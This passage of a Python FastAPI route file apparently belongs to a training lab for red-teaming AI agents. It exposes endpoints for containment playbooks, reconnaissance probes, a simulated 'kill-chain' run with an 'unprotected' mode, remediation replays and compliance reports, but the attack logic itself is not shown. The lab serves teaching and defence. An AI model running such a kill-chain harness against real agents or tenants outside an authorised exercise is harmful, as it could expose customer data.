    scopes = payload.get("scopes") if isinstance(payload.get("scopes"), list) else None
    session_id = str(payload["session_id"]) if payload.get("session_id") else None
    mode_override = str(payload["mode"]) if payload.get("mode") else None
    return ce.ENGINE.rotate_credentials(
        tenant_id=tenant_id,
        scopes=scopes,
        session_id=session_id,
        mode_override=mode_override,
    )


@app.post("/api/v1/containment/trigger-playbook")
def containment_v36_trigger_playbook(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    playbook_id = str(payload.get("playbook_id") or "PB-01-EXFIL-CONTAINMENT")
    session_id = str(payload.get("session_id") or "sess-agent-9042")
    tenant_id = str(payload.get("tenant_id") or "tenant-acme")
    alert_source = str(payload.get("alert_source") or "forensics_engine:INC-2026-0936")
    mode_override = str(payload["mode"]) if payload.get("mode") else None
    try:
        return ce.ENGINE.trigger_playbook(
            playbook_id=playbook_id,
            session_id=session_id,
            tenant_id=tenant_id,
            alert_source=alert_source,
            mode_override=mode_override,
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc))


@app.post("/api/v1/containment/check-action")
def containment_v36_check_action(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    return ce.ENGINE.check_action(
        session_id=str(payload.get("session_id") or "sess-agent-9042"),
        tenant_id=str(payload.get("tenant_id") or "tenant-acme"),
        tool_name=str(payload.get("tool_name") or "export_customer_records"),
        presented_secret=str(payload.get("presented_secret") or ""),
        mode_override=str(payload["mode"]) if payload.get("mode") else None,
    )


@app.post("/api/v1/containment/verify-receipt")
def containment_v36_verify_receipt(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    receipt = payload.get("receipt")
    if receipt is None:
        if not ce.ENGINE.receipts:
            ce.ENGINE.trigger_playbook(mode_override="hardened")
        receipt = ce.ENGINE.receipts[-1]
    if payload.get("simulate_tamper"):
        receipt = ce.tamper_receipt_demo(receipt)
    return ce.verify_receipt(receipt)


@app.post("/api/v1/containment/reset")
def containment_v36_reset() -> dict[str, Any]:
    return ce.ENGINE.reset()


# --- Stage 10 Capstone Lesson 37: Scoping & Reconnaissance (MITRE ATLAS AML.T0116) ---

@app.get("/api/v1/capstone/recon/status")
def capstone_recon_v37_status() -> dict[str, Any]:
    return cap_recon.ENGINE.status()


@app.post("/api/v1/capstone/recon/validate-probe")
def capstone_recon_v37_validate_probe(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    return cap_recon.ENGINE.validate_probe(
        target=str(payload.get("target") or "127.0.0.1:8080"),
        tenant_id=str(payload.get("tenant_id") or "tenant-acme"),
        method=str(payload.get("method") or "GET"),
        probe_rpm=int(payload.get("probe_rpm") or 12),
    )


@app.post("/api/v1/capstone/recon/run")
def capstone_recon_v37_run(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    mode = str(payload.get("mode") or "structured")
    try:
        return cap_recon.ENGINE.run_recon(mode=mode)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc))


@app.get("/api/v1/capstone/recon/map")
def capstone_recon_v37_map() -> dict[str, Any]:
    return {
        "engagement_id": cap_recon.ENGINE.scope["engagement_id"],
        "mode": cap_recon.ENGINE.last_mode,
        "ascii_map": cap_recon.ENGINE.get_ascii_map(),
    }


@app.get("/api/v1/capstone/recon/report")
def capstone_recon_v37_report() -> HTMLResponse:
    return HTMLResponse(cap_recon.ENGINE.get_html_report())


@app.post("/api/v1/capstone/recon/reset")
def capstone_recon_v37_reset() -> dict[str, Any]:
    return cap_recon.ENGINE.reset()

# --- Stage 10 Capstone Lesson 38: Full Kill-Chain Harness & Forensic Telemetry ---

@app.get("/api/v1/capstone/killchain/status")
def capstone_killchain_v38_status() -> dict[str, Any]:
    return cap_kc.ENGINE.status()


@app.post("/api/v1/capstone/killchain/execute")
def capstone_killchain_v38_execute(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    tenant_id = str(payload.get("tenant_id") or "tenant-staging")
    mode = str(payload.get("mode") or "unprotected")
    method = str(payload.get("method") or "POST")
    try:
        return cap_kc.ENGINE.execute_kill_chain(
            tenant_id=tenant_id,
            mode=mode,
            method=method,
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc))


@app.post("/api/v1/capstone/killchain/verify-evidence")
def capstone_killchain_v38_verify(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    return cap_kc.ENGINE.verify_evidence(
        bundle=payload.get("bundle"),
        simulate_tamper=bool(payload.get("simulate_tamper", False)),
    )


@app.get("/api/v1/capstone/killchain/graph")
def capstone_killchain_v38_graph() -> dict[str, Any]:
    return cap_kc.ENGINE.get_graph()


@app.post("/api/v1/capstone/killchain/reset")
def capstone_killchain_v38_reset() -> dict[str, Any]:
    return cap_kc.ENGINE.reset()


# --- Stage 10 Capstone Lesson 39: Remediation & Zero-Regression CI Verification ---

@app.get("/api/v1/capstone/remediation/status")
def capstone_remediation_v39_status() -> dict[str, Any]:
    return cap_rem.ENGINE.status()


@app.post("/api/v1/capstone/remediation/replay")
def capstone_remediation_v39_replay(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    mode = str(payload.get("mode") or "hardened")
    tenant_id = str(payload.get("tenant_id") or "tenant-staging")
    try:
        return cap_rem.ENGINE.run_replay(mode=mode, tenant_id=tenant_id)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc))


@app.post("/api/v1/capstone/remediation/regressions")
def capstone_remediation_v39_regressions() -> dict[str, Any]:
    return cap_rem.ENGINE.run_benign_regression_suite()


@app.post("/api/v1/capstone/remediation/verify-all")
def capstone_remediation_v39_verify_all(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    tenant_id = str(payload.get("tenant_id") or "tenant-staging")
    return cap_rem.ENGINE.run_full_verification(tenant_id=tenant_id)


@app.post("/api/v1/capstone/remediation/verify-attestation")
def capstone_remediation_v39_attestation(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    return cap_rem.ENGINE.verify_attestation(
        simulate_tamper=bool(payload.get("simulate_tamper", False)),
    )


@app.post("/api/v1/capstone/remediation/reset")
def capstone_remediation_v39_reset() -> dict[str, Any]:
    return cap_rem.ENGINE.reset()

# --- Stage 10 Finale Lesson 40: Enterprise Agentic Red-Team Report & Compliance Evidence Engine ---

@app.get("/api/v1/capstone/report/status")
def capstone_report_v40_status() -> dict[str, Any]:
    return cap_rpt.ENGINE.status()


@app.post("/api/v1/capstone/report/evaluate-naive")
def capstone_report_v40_naive(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    return cap_rpt.ENGINE.run_naive_evaluation(report=payload.get("report"))


@app.post("/api/v1/capstone/report/generate")
def capstone_report_v40_generate(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    tenant_id = str(payload.get("tenant_id") or "tenant-staging")
    prepared_by = str(payload.get("prepared_by") or "Emmanuel Corels — Lead Agentic Red-Team Architect")
    ci_pytest_passed = int(payload.get("ci_pytest_passed") or 920)
    return cap_rpt.ENGINE.generate_enterprise_report(
        tenant_id=tenant_id,
        prepared_by=prepared_by,
        ci_pytest_passed=ci_pytest_passed,
    )


@app.post("/api/v1/capstone/report/verify")
def capstone_report_v40_verify(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    return cap_rpt.ENGINE.verify_report(
        report=payload.get("report"),
        simulate_tamper=bool(payload.get("simulate_tamper", False)),
    )


@app.get("/api/v1/capstone/report/export/markdown")
def capstone_report_v40_export_md() -> HTMLResponse:
    return HTMLResponse(content=cap_rpt.ENGINE.export_markdown(), media_type="text/markdown; charset=utf-8")


@app.get("/api/v1/capstone/report/export/html")
def capstone_report_v40_export_html() -> HTMLResponse:
    return HTMLResponse(content=cap_rpt.ENGINE.export_html())


@app.post("/api/v1/capstone/report/reset")
def capstone_report_v40_reset() -> dict[str, Any]:
    return cap_rpt.ENGINE.reset()
